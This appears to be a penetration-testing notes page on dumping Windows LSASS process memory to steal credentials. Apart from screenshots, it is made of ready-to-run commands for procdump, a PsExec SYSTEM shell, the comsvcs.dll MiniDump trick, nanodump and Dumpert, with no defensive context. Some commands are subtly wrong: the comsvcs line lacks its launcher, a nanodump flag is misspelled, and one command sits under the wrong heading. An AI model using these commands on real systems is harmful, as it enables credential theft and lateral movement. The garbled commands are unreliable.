# LSASS Dumping

## LSASS - Techniques

* Task Manager
* Procdump
* System Informer
* Comsvcs.dll
* Nanodump
* Dumpert

## Lsass Dump: Task Manager

<figure><img src="../../../.gitbook/assets/image (14).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (15).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (16).png" alt=""><figcaption></figcaption></figure>

```sh
procdump.exe -accepteula -ma lsass.exe lsadump.dmp
```

Lsass Dump: System&#x20;Informer
--------------

<figure><img src="../../../.gitbook/assets/image (17).png" alt=""><figcaption></figcaption></figure>

## Lsass Dump: Comsvcs.dll

<figure><img src="../../../.gitbook/assets/image (18).png" alt=""><figcaption></figcaption></figure>

```sh
./PsExec -i -d -s cmd.exe
```

```sh
C:\Windows\System32\comsvcs.dll, MiniDump 688 C:\Users\<user>\Documente\cred_tools\lsass_dump\dmp\lsass.dmp full
```

## Lsass Dump: Nanodump

<figure><img src="../../../.gitbook/assets/image (19).png" alt=""><figcaption></figcaption></figure>

```sh
./nanodump.x64.exe --write normal_lsass.dmp
```

```sh
./nanodump.x64.exe --silen-process-exit .\wer_lsas
```

## Lsass Dump: Dumpert

<figure><img src="../../../.gitbook/assets/image (20).png" alt=""><figcaption></figcaption></figure>

```sh
Outflank-Dumpert.exe
```
